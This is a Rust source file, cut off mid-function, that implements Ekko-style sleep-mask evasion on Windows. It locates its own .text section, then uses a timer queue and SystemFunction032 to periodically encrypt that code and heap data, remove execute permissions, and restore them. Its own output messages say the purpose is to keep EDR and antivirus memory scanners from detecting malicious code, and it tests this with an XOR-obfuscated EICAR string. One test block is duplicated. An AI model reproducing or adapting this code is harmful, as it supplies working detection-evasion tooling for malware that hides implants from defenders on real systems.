// #![windows_subsystem = "windows"]  // Temporarily commented out for debugging

use std::ffi::c_void;
use windows::Win32::Foundation::*;
use windows::Win32::System::Threading::{
    CreateEventA, CreateTimerQueue, CreateTimerQueueTimer, DeleteTimerQueue, WaitForSingleObject,
    WT_EXECUTEINTIMERTHREAD, GetCurrentProcess, SetEvent, INFINITE, Sleep, HANDLE
};
use windows::Win32::System::Memory::{VirtualProtect, PAGE_READWRITE, PAGE_NOACCESS, PAGE_READONLY, VirtualAlloc, VirtualFree, MEM_COMMIT, MEM_RELEASE};
use windows::Win32::System::Diagnostics::Debug::{CONTEXT, RtlCaptureContext};
use windows::Win32::System::Memory::PAGE_PROTECTION_FLAGS;

#[repr(C)]
pub struct USTRING {
    pub Length: u32,
    pub MaximumLength: u32,
    pub Buffer: *mut u8,
}

#[repr(C)]
pub struct IMAGE_DOS_HEADER {
    pub e_magic: u16,
    pub e_cblp: u16,
    pub e_cp: u16,
    pub e_crlc: u16,
    pub e_cparhdr: u16,
    pub e_minalloc: u16,
    pub e_maxalloc: u16,
    pub e_ss: u16,
    pub e_sp: u16,
    pub e_csum: u16,
    pub e_ip: u16,
    pub e_cs: u16,
    pub e_lfarlc: u16,
    pub e_ovno: u16,
    pub e_res: [u16; 4],
    pub e_oemid: u16,
    pub e_oeminfo: u16,
    pub e_res2: [u16; 10],
    pub e_lfanew: i32,
}

#[repr(C)]
pub struct IMAGE_FILE_HEADER {
    pub Machine: u16,
    pub NumberOfSections: u16,
    pub TimeDateStamp: u32,
    pub PointerToSymbolTable: u32,
    pub NumberOfSymbols: u32,
    pub SizeOfOptionalHeader: u16,
    pub Characteristics: u16,
}

#[repr(C)]
pub struct IMAGE_OPTIONAL_HEADER64 {
    pub Magic: u16,
    pub MajorLinkerVersion: u8,
    pub MinorLinkerVersion: u8,
    pub SizeOfCode: u32,
    pub SizeOfInitializedData: u32,
    pub SizeOfUninitializedData: u32,
    pub AddressOfEntryPoint: u32,
    pub BaseOfCode: u32,
    pub ImageBase: u64,
    pub SectionAlignment: u32,
    pub FileAlignment: u32,
    pub MajorOperatingSystemVersion: u16,
    pub MinorOperatingSystemVersion: u16,
    pub MajorImageVersion: u16,
    pub MinorImageVersion: u16,
    pub MajorSubsystemVersion: u16,
    pub MinorSubsystemVersion: u16,
    pub Win32VersionValue: u32,
    pub SizeOfImage: u32,
    // ... Add other fields if needed ...
}

#[repr(C)]
pub struct IMAGE_SECTION_HEADER {
    pub Name: [u8; 8],
    pub Misc: u32,
    pub VirtualAddress: u32,
    pub SizeOfRawData: u32,
    pub PointerToRawData: u32,
    pub PointerToRelocations: u32,
    pub PointerToLinenumbers: u32,
    pub NumberOfRelocations: u16,
    pub NumberOfLinenumbers: u16,
    pub Characteristics: u32,
}

#[repr(C)]
pub struct IMAGE_NT_HEADERS64 {
    pub Signature: u32,
    pub FileHeader: IMAGE_FILE_HEADER,
    pub OptionalHeader: IMAGE_OPTIONAL_HEADER64,
}


unsafe extern "system" {
    fn SystemFunction032(data: *const USTRING, key: *const USTRING) -> i32;
    fn NtContinue(ctx: *const CONTEXT, test_alert: i32) -> i32;
    fn GetModuleHandleA(lpModuleName: *const i8) -> *mut c_void;
    fn VirtualQuery(lpAddress: *const c_void, lpBuffer: *mut MEMORY_BASIC_INFORMATION, dwLength: usize) -> usize;
}

#[repr(C)]
pub struct MEMORY_BASIC_INFORMATION {
    pub BaseAddress: *mut c_void,
    pub AllocationBase: *mut c_void,
    pub AllocationProtect: u32,
    pub RegionSize: usize,
    pub State: u32,
    pub Protect: u32,
    pub Type: u32,
}

// EICAR string XOR obfuscated (Key: 0x42)
// Deobfuscated at runtime using XOR
const EICAR_XOR_KEY: u8 = 0x42;
const EICAR_OBFUSCATED: &[u8] = &[
    0x1A, 0x77, 0x0D, 0x63, 0x12, 0x67, 0x02, 0x03, 0x12, 0x19, 0x76, 0x1E, 0x12, 0x18, 0x1A, 0x77,
    0x76, 0x6A, 0x12, 0x1C, 0x6B, 0x75, 0x01, 0x01, 0x6B, 0x75, 0x3F, 0x66, 0x07, 0x0B, 0x01, 0x03,
    0x10, 0x6F, 0x11, 0x16, 0x03, 0x0C, 0x00, 0x03, 0x10, 0x06, 0x6F, 0x03, 0x0C, 0x16, 0x09, 0x14,
    0x0B, 0x10, 0x17, 0x11, 0x6F, 0x16, 0x07, 0x11, 0x16, 0x6F, 0x04, 0x0B, 0x0E, 0x07, 0x63, 0x66,
    0x0A, 0x69, 0x0A, 0x68
];

// XOR deobfuscation function
fn decrypt_eicar() -> Vec<u8> {
    EICAR_OBFUSCATED.iter()
        .map(|&byte| byte ^ EICAR_XOR_KEY)
        .collect()
}

// Structure to hold .text segment information
#[derive(Debug, Clone)]
struct TextSegmentInfo {
    base_address: *mut c_void,
    size: usize,
    original_protect: PAGE_PROTECTION_FLAGS,
}

// Get .text segment information for current module
unsafe fn get_text_segment_info() -> Result<TextSegmentInfo, Box<dyn std::error::Error>> {
    let module_handle = GetModuleHandleA(std::ptr::null());
    if module_handle.is_null() {
        return Err("Failed to get module handle".into());
    }
    
    println!("[DEBUG] Module handle: 0x{:x}", module_handle as usize);
    
    // Parse PE headers to find .text section
    let dos_header = &*(module_handle as *const IMAGE_DOS_HEADER);
    if dos_header.e_magic != 0x5A4D {
        return Err("Invalid DOS header".into());
    }
    
    let nt_headers = &*((module_handle as usize + dos_header.e_lfanew as usize) as *const IMAGE_NT_HEADERS64);
    if nt_headers.Signature != 0x4550 {
        return Err("Invalid NT headers".into());
    }
    
    // Find .text section
    let sections_ptr = (nt_headers as *const _ as usize + 
                       std::mem::size_of::<IMAGE_NT_HEADERS64>()) as *const IMAGE_SECTION_HEADER;
    
    for i in 0..nt_headers.FileHeader.NumberOfSections {
        let section = &*sections_ptr.add(i as usize);
        let section_name = std::slice::from_raw_parts(section.Name.as_ptr(), 8);
        
        // Check if this is .text section
        if section_name.starts_with(b".text\0") || section_name.starts_with(b".text") {
            let text_base = (module_handle as usize + section.VirtualAddress as usize) as *mut c_void;
            let text_size = section.Misc as usize; // VirtualSize
            
            println!("[DEBUG] Found .text section:");
            println!("[DEBUG]   Base: 0x{:x}", text_base as usize);
            println!("[DEBUG]   Size: 0x{:x} ({} bytes)", text_size, text_size);
            println!("[DEBUG]   VirtualAddress: 0x{:x}", section.VirtualAddress);
            
            // Query current protection
            let mut mbi = MEMORY_BASIC_INFORMATION {
                BaseAddress: std::ptr::null_mut(),
                AllocationBase: std::ptr::null_mut(),
                AllocationProtect: 0,
                RegionSize: 0,
                State: 0,
                Protect: 0,
                Type: 0,
            };
            
            let query_result = VirtualQuery(text_base, &mut mbi, std::mem::size_of::<MEMORY_BASIC_INFORMATION>());
            if query_result == 0 {
                return Err("Failed to query memory protection".into());
            }
            
            println!("[DEBUG]   Current protection: 0x{:x}", mbi.Protect);
            
            return Ok(TextSegmentInfo {
                base_address: text_base,
                size: text_size,
                original_protect: PAGE_PROTECTION_FLAGS(mbi.Protect),
            });
        }
    }
    
    Err(".text section not found".into())
}

// Timer callback structure for thread-based sleep mask
struct SleepMaskContext {
    text_info: TextSegmentInfo,
    heap_data: Vec<u8>,
    heap_memory: *mut c_void,
    key_buf: [u8; 16],
    is_encrypted: bool,
}

// Timer callback function for sleep mask
unsafe extern "system" fn sleep_mask_timer_callback(
    lpParameter: *mut c_void,
    TimerOrWaitFired: i32,
) {
    if lpParameter.is_null() {
        return;
    }
    
    let context = &mut *(lpParameter as *mut SleepMaskContext);
    
    println!("[TIMER] Sleep mask timer callback triggered");
    println!("[TIMER] Current encryption state: {}", context.is_encrypted);
    
    let mut key = USTRING {
        Length: context.key_buf.len() as u32,
        MaximumLength: context.key_buf.len() as u32,
        Buffer: context.key_buf.as_mut_ptr(),
    };
    
    if !context.is_encrypted {
        // === SLEEP PHASE: ENCRYPT AND REMOVE EXECUTE PERMISSIONS ===
        println!("[TIMER] === SLEEP PHASE: ENCRYPTION + REMOVE EXECUTE ===");
        
        // 1. Remove execute permissions from .text segment
        println!("[TIMER] Removing execute permissions from .text segment...");
        let mut old_protect = PAGE_PROTECTION_FLAGS(0);
        
        // First change to READ-ONLY (no execute)
        let vp_result = VirtualProtect(
            context.text_info.base_address,
            context.text_info.size,
            PAGE_READWRITE, // RW for encryption
            &mut old_protect,
        );
        
        if vp_result.is_ok() {
            println!("[TIMER] .text protection changed to RW for encryption");
            
            // 2. Encrypt .text segment
            println!("[TIMER] Encrypting .text segment...");
            let mut text_img = USTRING {
                Length: context.text_info.size as u32,
                MaximumLength: context.text_info.size as u32,
                Buffer: context.text_info.base_address as *mut u8,
            };
            
            let encrypt_result = SystemFunction032(&mut text_img, &mut key);
            if encrypt_result == 0 {
                println!("[TIMER] .text segment encrypted successfully");
            } else {
                println!("[TIMER] Failed to encrypt .text segment: {}", encrypt_result);
            }
            
            // 3. Set to READ-ONLY (NO EXECUTE) to prevent code execution
            let vp_readonly_result = VirtualProtect(
                context.text_info.base_address,
                context.text_info.size,
                PAGE_READONLY, // NO EXECUTE permission
                &mut old_protect,
            );
            
            if vp_readonly_result.is_ok() {
                println!("[TIMER] .text segment set to READ-only (NO EXECUTE)");
                println!("[TIMER] Code execution is now PREVENTED");
            } else {
                println!("[TIMER] Warning: Failed to set read-only protection");
            }
        }
        
        // 4. Encrypt heap data and protect
        if !context.heap_memory.is_null() && !context.heap_data.is_empty() {
            println!("[TIMER] Encrypting heap data...");
            let mut heap_img = USTRING {
                Length: context.heap_data.len() as u32,
                MaximumLength: context.heap_data.len() as u32,
                Buffer: context.heap_data.as_mut_ptr(),
            };
            
            let encrypt_result = SystemFunction032(&mut heap_img, &mut key);
            if encrypt_result == 0 {
                println!("[TIMER] Heap data encrypted successfully");
            }
            
            // Remove access to heap memory
            let mut old_protect = PAGE_PROTECTION_FLAGS(0);
            let _ = VirtualProtect(
                context.heap_memory,
                context.heap_data.len(),
                PAGE_NOACCESS,
                &mut old_protect,
            );
            println!("[TIMER] Heap memory set to NO ACCESS");
        }
        
        context.is_encrypted = true;
        println!("[TIMER] === SLEEP PHASE COMPLETED ===");
        println!("[TIMER] Memory is ENCRYPTED and EXECUTE permissions REMOVED");
        println!("[TIMER] EDR/AV scanners should NOT detect malicious code");
        
    } else {
        // === WAKE PHASE: DECRYPT AND RESTORE EXECUTE PERMISSIONS ===
        println!("[TIMER] === WAKE PHASE: DECRYPTION + RESTORE EXECUTE ===");
        
        // 1. Restore heap data access first
        if !context.heap_memory.is_null() && !context.heap_data.is_empty() {
            println!("[TIMER] Restoring heap data access...");
            
            // Restore heap memory protection
            let mut old_protect = PAGE_PROTECTION_FLAGS(0);
            let _ = VirtualProtect(
                context.heap_memory,
                context.heap_data.len(),
                PAGE_READWRITE,
                &mut old_protect,
            );
            
            // Decrypt heap data
            println!("[TIMER] Decrypting heap data...");
            let mut heap_img = USTRING {
                Length: context.heap_data.len() as u32,
                MaximumLength: context.heap_data.len() as u32,
                Buffer: context.heap_data.as_mut_ptr(),
            };
            
            let decrypt_result = SystemFunction032(&mut heap_img, &mut key);
            if decrypt_result == 0 {
                println!("[TIMER] Heap data decrypted successfully");
            }
        }
        
        // 2. Restore .text segment protection for decryption
        println!("[TIMER] Restoring .text segment for decryption...");
        let mut old_protect = PAGE_PROTECTION_FLAGS(0);
        
        let vp_result = VirtualProtect(
            context.text_info.base_address,
            context.text_info.size,
            PAGE_READWRITE, // RW for decryption
            &mut old_protect,
        );
        
        if vp_result.is_ok() {
            println!("[TIMER] .text protection changed to RW for decryption");
            
            // 3. Decrypt .text segment
            println!("[TIMER] Decrypting .text segment...");
            let mut text_img = USTRING {
                Length: context.text_info.size as u32,
                MaximumLength: context.text_info.size as u32,
                Buffer: context.text_info.base_address as *mut u8,
            };
            
            let decrypt_result = SystemFunction032(&mut text_img, &mut key);
            if decrypt_result == 0 {
                println!("[TIMER] .text segment decrypted successfully");
            } else {
                println!("[TIMER] Failed to decrypt .text segment: {}", decrypt_result);
            }
            
            // 4. RESTORE EXECUTE PERMISSIONS - Critical for code execution
            println!("[TIMER] Restoring EXECUTE permissions to .text segment...");
            let vp_execute_result = VirtualProtect(
                context.text_info.base_address,
                context.text_info.size,
                context.text_info.original_protect, // Restore original protection (typically PAGE_EXECUTE_READ)
                &mut old_protect,
            );
            
            if vp_execute_result.is_ok() {
                println!("[TIMER] .text segment EXECUTE permissions RESTORED");
                println!("[TIMER] Code execution is now ENABLED");
            } else {
                println!("[TIMER] ERROR: Failed to restore execute permissions!");
                println!("[TIMER] This may cause application crashes!");
            }
        }
        
        context.is_encrypted = false;
        println!("[TIMER] === WAKE PHASE COMPLETED ===");
        println!("[TIMER] Memory is DECRYPTED and EXECUTE permissions RESTORED");
        println!("[TIMER] Application can now execute normally");
    }
    
    println!("[TIMER] Timer callback completed - next trigger in 5 seconds");
}

unsafe fn advanced_thread_sleep_mask() -> Result<(), Box<dyn std::error::Error>> {
    println!("[*] Running Advanced Thread-based Sleep Mask");
    println!("[*] Features: .text segment encryption + CreateTimerQueueTimer + Execute Permission Management");
    println!("=====================================");
    println!("[*] EXECUTE PERMISSION CONTROL:");
    println!("    SLEEP: Remove execute permissions from .text segment");
    println!("    WAKE:  Restore execute permissions to .text segment");
    println!("    This prevents code execution during sleep phase");
    println!("=====================================");
    
    // Phase 1: Get .text segment information
    println!("\n=== PHASE 1: .TEXT SEGMENT ANALYSIS ===");
    let text_info = get_text_segment_info()?;
    println!("[+] .text segment information acquired:");
    println!("    Base: 0x{:x}", text_info.base_address as usize);
    println!("    Size: {} bytes", text_info.size);
    println!("    Original protection: {:?}", text_info.original_protect);
    
    // Phase 2: Prepare EICAR test data
    println!("\n=== PHASE 2: EICAR TEST DATA PREPARATION ===");
    let eicar_data = decrypt_eicar();
    println!("[+] EICAR test data prepared: {} bytes", eicar_data.len());
    
    // Allocate heap memory for EICAR
    let heap_memory = VirtualAlloc(
        None,
        8192,
        MEM_COMMIT,
        PAGE_READWRITE,
    );
    
    if heap_memory.is_null() {
        return Err("Failed to allocate heap memory".into());
    }
    
    println!("[+] Heap memory allocated: 0x{:x}", heap_memory as usize);
    
    // Copy EICAR to heap
    let heap_slice = std::slice::from_raw_parts_mut(heap_memory as *mut u8, 8192);
    heap_slice[..eicar_data.len()].copy_from_slice(&eicar_data);
    
    // Phase 3: Setup timer context
    println!("\n=== PHASE 3: TIMER QUEUE SETUP ===");
    
    let mut context = Box::new(SleepMaskContext {
        text_info: text_info.clone(),
        heap_data: eicar_data,
        heap_memory,
        key_buf: [0xAA, 0xBB, 0xCC, 0xDD, 0xEE, 0xFF, 0x11, 0x22, 
                  0x33, 0x44, 0x55, 0x66, 0x77, 0x88, 0x99, 0x00],
        is_encrypted: false,
    });
    
    // Create timer queue
    let timer_queue = CreateTimerQueue()?;
    println!("[+] Timer queue created: 0x{:x}", timer_queue.0 as usize);
    
    // Create timer for alternating encryption/decryption
    let mut timer_handle = HANDLE::default();
    let due_time = 2000; // 2 seconds initial delay
    let period = 5000;   // 5 seconds interval
    
    let context_ptr = context.as_mut() as *mut SleepMaskContext as *mut c_void;
    
    let timer_result = CreateTimerQueueTimer(
        &mut timer_handle,
        timer_queue,
        Some(sleep_mask_timer_callback),
        Some(context_ptr),
        due_time,
        period,
        WT_EXECUTEINTIMERTHREAD,
    );
    
    if timer_result.is_err() {
        DeleteTimerQueue(timer_queue);
        VirtualFree(heap_memory, 0, MEM_RELEASE);
        return Err("Failed to create timer queue timer".into());
    }
    
    println!("[+] Timer created: 0x{:x}", timer_handle.0 as usize);
    println!("[+] Timer will trigger every {} ms", period);
    
    // Phase 4: Run test cycles
    println!("\n=== PHASE 4: RUNNING SLEEP MASK CYCLES ===");
    println!("[INFO] Test will run for 60 seconds (12 cycles)");
    println!("[INFO] Each cycle: 5 seconds with alternating encryption/decryption");
    println!("[INFO] Press Ctrl+C to stop early");
    
    for cycle in 1..=12 {
        println!("\n--- CYCLE {} ---", cycle);
        println!("[INFO] Waiting for timer callback...");
        
        // Wait for 5 seconds
        Sleep(5000);
        
        // Status check
        let encryption_status = if context.is_encrypted { "ENCRYPTED" } else { "DECRYPTED" };
        println!("[STATUS] Current state: {}", encryption_status);
        println!("[STATUS] .text segment: {} bytes at 0x{:x}", 
                text_info.size, text_info.base_address as usize);
        println!("[STATUS] Heap data: {} bytes at 0x{:x}", 
                context.heap_data.len(), heap_memory as usize);
    }
    
    // Phase 5: Cleanup
    println!("\n=== PHASE 5: CLEANUP ===");
    
    // Ensure memory is decrypted before cleanup
    if context.is_encrypted {
        println!("[+] Performing final decryption...");
        sleep_mask_timer_callback(context_ptr, 0);
    }
    
    // Delete timer queue (this also deletes all timers)
    let delete_result = DeleteTimerQueue(timer_queue);
    if delete_result.is_ok() {
        println!("[+] Timer queue deleted successfully");
    } else {
        println!("[-] Warning: Failed to delete timer queue");
    }
    
    // Free heap memory
    let free_result = VirtualFree(heap_memory, 0, MEM_RELEASE);
    if free_result.is_ok() {
        println!("[+] Heap memory freed successfully");
    } else {
        println!("[-] Warning: Failed to free heap memory");
    }
    
    println!("[SUCCESS] Advanced Thread Sleep Mask test completed!");
    Ok(())
}
unsafe fn test_eicar_with_sleep_mask_infinite() -> Result<(), Box<dyn std::error::Error>> {
    println!("[*] Running EICAR Sleep Mask Test (INFINITE LOOP MODE)");
    println!("[*] WARNING: This test contains XOR-obfuscated EICAR string for AV detection testing");
    println!("[*] Purpose: Verify Sleep Mask effectiveness against memory scanning");
    println!("[*] Mode: 4-minute intervals for detailed analysis");
    
    // Phase 0: Restore EICAR string using XOR deobfuscation
    println!("\n=== PHASE 0: XOR DEOBFUSCATION ===");
    println!("[DEBUG] Decrypting XOR-obfuscated EICAR string...");
    let mut eicar_heap = decrypt_eicar();
    println!("[*] WARNING: This test contains XOR-obfuscated EICAR string for AV detection testing");
    println!("[*] Purpose: Verify Sleep Mask effectiveness against memory scanning");
    println!("[*] Mode: 4-minute intervals for detailed analysis");
    
    // Phase 0: Restore EICAR string using XOR deobfuscation
    println!("\n=== PHASE 0: XOR DEOBFUSCATION ===");
    println!("[DEBUG] Decrypting XOR-obfuscated EICAR string...");
    let mut eicar_heap = decrypt_eicar();
    let eicar_size = eicar_heap.len();
    
    println!("[DEBUG] XOR key: 0x{:02x}", EICAR_XOR_KEY);
    println!("[DEBUG] EICAR string loaded in heap memory");
    println!("[DEBUG] EICAR length: {} bytes", eicar_size);
    println!("[DEBUG] Heap address: 0x{:x}", eicar_heap.as_ptr() as usize);
    println!("[DEBUG] Obfuscated bytes: {:02x} {:02x} {:02x} {:02x} (static)", 
             EICAR_OBFUSCATED[0], EICAR_OBFUSCATED[1], EICAR_OBFUSCATED[2], EICAR_OBFUSCATED[3]);
    println!("[DEBUG] Deobfuscated bytes: {:02x} {:02x} {:02x} {:02x} (runtime)", 
             eicar_heap[0], eicar_heap[1], eicar_heap[2], eicar_heap[3]);
    
    // Allocate additional memory area (increase overall process memory usage)
    let heap_memory = VirtualAlloc(
        None,
        8192, // 8KB
        MEM_COMMIT,
        PAGE_READWRITE,
    );
    
    if heap_memory.is_null() {
        return Err("Failed to allocate heap memory for EICAR test".into());
    }
    
    println!("[DEBUG] Additional heap memory allocated at: 0x{:x}", heap_memory as usize);
    
    // Copy EICAR string to memory area (separate from heap)
    let test_data = std::slice::from_raw_parts_mut(heap_memory as *mut u8, 8192);
    test_data[..eicar_size].copy_from_slice(&eicar_heap);
    
    // Verify heap EICAR string status (no string display)
    println!("[DEBUG] EICAR payload copied to allocated memory");
    println!("[DEBUG] Heap data validation: {} bytes copied", eicar_size);
    
    // Prepare encryption key
    let mut key_buf: [u8; 16] = [0xDE, 0xAD, 0xBE, 0xEF, 0xCA, 0xFE, 0xBA, 0xBE, 
                                 0xFE, 0xED, 0xFA, 0xCE, 0xDE, 0xAD, 0xC0, 0xDE];
    let mut key = USTRING {
        Length: key_buf.len() as u32,
        MaximumLength: key_buf.len() as u32,
        Buffer: key_buf.as_mut_ptr(),
    };

    // EICAR for heap encryption
    let mut heap_img = USTRING {
        Length: eicar_size as u32,
        MaximumLength: eicar_size as u32,
        Buffer: eicar_heap.as_mut_ptr(),
    };
    
    // EICAR for memory area
    let mut memory_img = USTRING {
        Length: eicar_size as u32,
        MaximumLength: eicar_size as u32,
        Buffer: heap_memory as *mut u8,
    };

    println!("\n[INFO] ============================================");
    println!("[INFO]  STARTING INFINITE LOOP TEST");
    println!("[INFO]  4-minute intervals for detailed analysis");
    println!("[INFO]  Press Ctrl+C to stop");
    println!("[INFO] ============================================");
    
    let mut cycle = 1;
    
    loop {
        println!("\n=== CYCLE {} ===", cycle);
        let cycle_start = std::time::Instant::now();
        
        // Phase 1: Plain EICAR strings exist in memory
        println!("\n--- PHASE 1: PLAIN EICAR IN MEMORY (4 minutes) ---");
        println!("[WARNING] EICAR string is now VISIBLE in memory!");
        println!("[INFO] Memory scanner would detect this as malware");
        println!("[INFO] Current time: {:?}", std::time::SystemTime::now());
        println!("[DEBUG] Heap payload: {} bytes at 0x{:x}", eicar_size, eicar_heap.as_ptr() as usize);
        println!("[DEBUG] Memory payload: {} bytes at 0x{:x}", eicar_size, heap_memory as usize);
        
        // Wait 4 minutes in plain state
        println!("[DEBUG] Waiting 4 minutes with PLAIN EICAR visible...");
        Sleep(240000); // 4 minutes = 240,000ms
        
        // Phase 2: Encrypt EICAR strings (start masking)
        println!("\n--- PHASE 2: MASKING EICAR STRINGS ---");
        
        // Encrypt EICAR in heap area
        println!("[DEBUG] Encrypting EICAR in heap...");
        let heap_encrypt_result = SystemFunction032(&mut heap_img, &mut key);
        if heap_encrypt_result != 0 {
            VirtualFree(heap_memory, 0, MEM_RELEASE);
            return Err("Failed to encrypt EICAR in heap".into());
        }
        
        // Encrypt EICAR in memory area
        println!("[DEBUG] Encrypting EICAR in allocated memory...");
        let memory_encrypt_result = SystemFunction032(&mut memory_img, &mut key);
        if memory_encrypt_result != 0 {
            VirtualFree(heap_memory, 0, MEM_RELEASE);
            return Err("Failed to encrypt EICAR in memory".into());
        }
        
        println!("[DEBUG] Both EICAR strings encrypted successfully");
        println!("[DEBUG] Heap encrypted bytes: {:02x} {:02x} {:02x} {:02x}", 
                 eicar_heap[0], eicar_heap[1], eicar_heap[2], eicar_heap[3]);
        println!("[DEBUG] Memory encrypted bytes: {:02x} {:02x} {:02x} {:02x}", 
                 test_data[0], test_data[1], test_data[2], test_data[3]);

        // Change memory protection (NoAccess)
        let mut old_protect = PAGE_PROTECTION_FLAGS(0);
        let vp_result = VirtualProtect(
            heap_memory,
            8192,
            PAGE_NOACCESS,
            &mut old_protect,
        );
        
        if vp_result.is_err() {
            VirtualFree(heap_memory, 0, MEM_RELEASE);
            return Err("Failed to set memory protection".into());
        }
        
        println!("[DEBUG] Memory protection set to NoAccess");
        println!("[INFO] EICAR strings are now MASKED and PROTECTED");

        // Phase 3: Masking state during sleep (4 minutes)
        println!("\n--- PHASE 3: SLEEP WITH MASKED EICAR (4 minutes) ---");
        println!("[INFO] Entering sleep state - Memory scanner should NOT detect EICAR");
        println!("[INFO] Current time: {:?}", std::time::SystemTime::now());
        
        // Wait 4 minutes in masked state
        println!("[DEBUG] Sleeping for 4 minutes with MASKED EICAR...");
        Sleep(240000); // 4 minutes = 240,000ms
        
        // Phase 4: Unmasking (deobfuscation)
        println!("\n--- PHASE 4: UNMASKING EICAR STRINGS ---");
        
        // Restore memory protection
        let vp_result = VirtualProtect(
            heap_memory,
            8192,
            PAGE_READWRITE,
            &mut old_protect,
        );
        
        if vp_result.is_err() {
            VirtualFree(heap_memory, 0, MEM_RELEASE);
            return Err("Failed to restore memory protection".into());
        }
        
        println!("[DEBUG] Memory protection restored to ReadWrite");

        // Decrypt EICAR in heap area
        println!("[DEBUG] Decrypting EICAR in heap...");
        let heap_decrypt_result = SystemFunction032(&mut heap_img, &mut key);
        if heap_decrypt_result != 0 {
            VirtualFree(heap_memory, 0, MEM_RELEASE);
            return Err("Failed to decrypt EICAR in heap".into());
        }
        
        // Decrypt EICAR in memory area
        println!("[DEBUG] Decrypting EICAR in allocated memory...");
        let memory_decrypt_result = SystemFunction032(&mut memory_img, &mut key);
        if memory_decrypt_result != 0 {
            VirtualFree(heap_memory, 0, MEM_RELEASE);
            return Err("Failed to decrypt EICAR in memory".into());
        }
        
        // Phase 5: Verification of decrypted state
        println!("\n--- PHASE 5: VERIFICATION OF UNMASKED EICAR ---");
        
        // Verify byte-by-byte without displaying strings
        println!("[DEBUG] Restored payload (heap): {} bytes, first 4 bytes: {:02x} {:02x} {:02x} {:02x}", 
                 eicar_size, eicar_heap[0], eicar_heap[1], eicar_heap[2], eicar_heap[3]);
        println!("[DEBUG] Restored payload (memory): {} bytes, first 4 bytes: {:02x} {:02x} {:02x} {:02x}", 
                 eicar_size, test_data[0], test_data[1], test_data[2], test_data[3]);
        
        println!("[WARNING] EICAR payloads are now VISIBLE again!");
        println!("[INFO] Memory scanner would detect this as malware");
        
        let cycle_elapsed = cycle_start.elapsed();
        println!("\n--- CYCLE {} COMPLETED in {:?} ---", cycle, cycle_elapsed);
        println!("[INFO] Next cycle will start immediately...");
        
        cycle += 1;
    }
}

unsafe fn ekko_obf(sleep_time: u32) -> Result<(), Box<dyn std::error::Error>> {
    println!("[*] Running ekko_obf (Safe version - Simplified for debugging)");
    
    // Test without Timer Queue, using direct approach
    let test_size = 4096;
    let test_memory = VirtualAlloc(
        None,
        test_size,
        MEM_COMMIT,
        PAGE_READWRITE,
    );
    
    if test_memory.is_null() {
        return Err("Failed to allocate test memory".into());
    }
    
    println!("[DEBUG] Test memory allocated at: 0x{:x}", test_memory as usize);
    
    // Initialize with test data
    let test_data = std::slice::from_raw_parts_mut(test_memory as *mut u8, test_size);
    for (i, byte) in test_data.iter_mut().enumerate() {
        *byte = (i % 256) as u8;
    }
    println!("[DEBUG] Test data initialized");

    let mut key_buf: [u8; 16] = [0x55; 16];
    let mut key = USTRING {
        Length: key_buf.len() as u32,
        MaximumLength: key_buf.len() as u32,
        Buffer: key_buf.as_mut_ptr(),
    };

    let mut img = USTRING {
        Length: test_size as u32,
        MaximumLength: test_size as u32,
        Buffer: test_memory as *mut u8,
    };

    // Simple test: encrypt → Sleep → decrypt
    println!("[DEBUG] Direct encryption test");
    let encrypt_result = SystemFunction032(&mut img, &mut key);
    println!("[DEBUG] Encrypt result: {}", encrypt_result);
    
    if encrypt_result == 0 {
        println!("[DEBUG] Test data encrypted. First few bytes: {:02x} {:02x} {:02x} {:02x}", 
                 test_data[0], test_data[1], test_data[2], test_data[3]);
        
        println!("[DEBUG] Sleep for {} ms", sleep_time);
        Sleep(sleep_time);
        println!("[DEBUG] Sleep completed");
        
        let decrypt_result = SystemFunction032(&mut img, &mut key);
        println!("[DEBUG] Decrypt result: {}", decrypt_result);
        
        if decrypt_result == 0 {
            println!("[DEBUG] Test data decrypted. First few bytes: {:02x} {:02x} {:02x} {:02x}", 
                     test_data[0], test_data[1], test_data[2], test_data[3]);
        }
    }

    // Free memory
    let free_result = VirtualFree(test_memory, 0, MEM_RELEASE);
    if free_result.is_ok() {
        println!("[DEBUG] Test memory freed successfully");
    } else {
        println!("[DEBUG] Warning: Failed to free test memory");
    }

    println!("[*] ekko_obf completed successfully!");
    Ok(())
}

unsafe fn ekko_direct(sleep_time: u32) -> Result<(), Box<dyn std::error::Error>> {
    println!("[*] Running ekko_direct (Safe version)");

    // Allocate safe test memory
    let test_size = 4096; // 4KB test data
    let test_memory = VirtualAlloc(
        None,
        test_size,
        MEM_COMMIT,
        PAGE_READWRITE,
    );
    
    if test_memory.is_null() {
        return Err("Failed to allocate test memory".into());
    }
    
    println!("[DEBUG] Test memory allocated at: 0x{:x}", test_memory as usize);
    
    // テストデータで初期化
    let test_data = std::slice::from_raw_parts_mut(test_memory as *mut u8, test_size);
    for (i, byte) in test_data.iter_mut().enumerate() {
        *byte = (i % 256) as u8;
    }
    println!("[DEBUG] Test data initialized");

    let mut old_protect = PAGE_PROTECTION_FLAGS(0);
    let mut key_buf: [u8; 16] = [0x55; 16];

    let mut key = USTRING {
        Length: key_buf.len() as u32,
        MaximumLength: key_buf.len() as u32,
        Buffer: key_buf.as_mut_ptr(),
    };

    let mut img = USTRING {
        Length: test_size as u32,
        MaximumLength: test_size as u32,
        Buffer: test_memory as *mut u8,
    };

    // 1. VirtualProtect (RW) - Target test memory
    println!("[DEBUG] VirtualProtect RW (test memory)");
    let vp_result = VirtualProtect(
        test_memory,
        test_size,
        PAGE_READWRITE,
        &mut old_protect,
    );
    
    match vp_result {
        Ok(_) => {
            println!("[DEBUG] VirtualProtect RW: SUCCESS, old protection: {:?}", old_protect);
        }
        Err(e) => {
            println!("[DEBUG] VirtualProtect RW: FAILED - {:?}", e);
            VirtualFree(test_memory, 0, MEM_RELEASE);
            return Err(format!("VirtualProtect failed: {:?}", e).into());
        }
    }

    // 2. SystemFunction032 (Encrypt)
    println!("[DEBUG] SystemFunction032 (encrypt)");
    let encrypt_result = SystemFunction032(&mut img, &mut key);
    println!("[DEBUG] Encrypt result: {}", encrypt_result);

    if encrypt_result != 0 {
        println!("[-] SystemFunction032 (encrypt) failed");
        VirtualFree(test_memory, 0, MEM_RELEASE);
        return Err("SystemFunction032 encryption failed".into());
    }

    println!("[DEBUG] Test data encrypted. First few bytes: {:02x} {:02x} {:02x} {:02x}", 
             test_data[0], test_data[1], test_data[2], test_data[3]);

    // 3. VirtualProtect (NoAccess) - Hide test memory
    println!("[DEBUG] VirtualProtect NoAccess (test memory)");
    let vp_result = VirtualProtect(
        test_memory,
        test_size,
        PAGE_NOACCESS,
        &mut old_protect,
    );
    
    match vp_result {
        Ok(_) => {
            println!("[DEBUG] VirtualProtect NoAccess: SUCCESS");
        }
        Err(e) => {
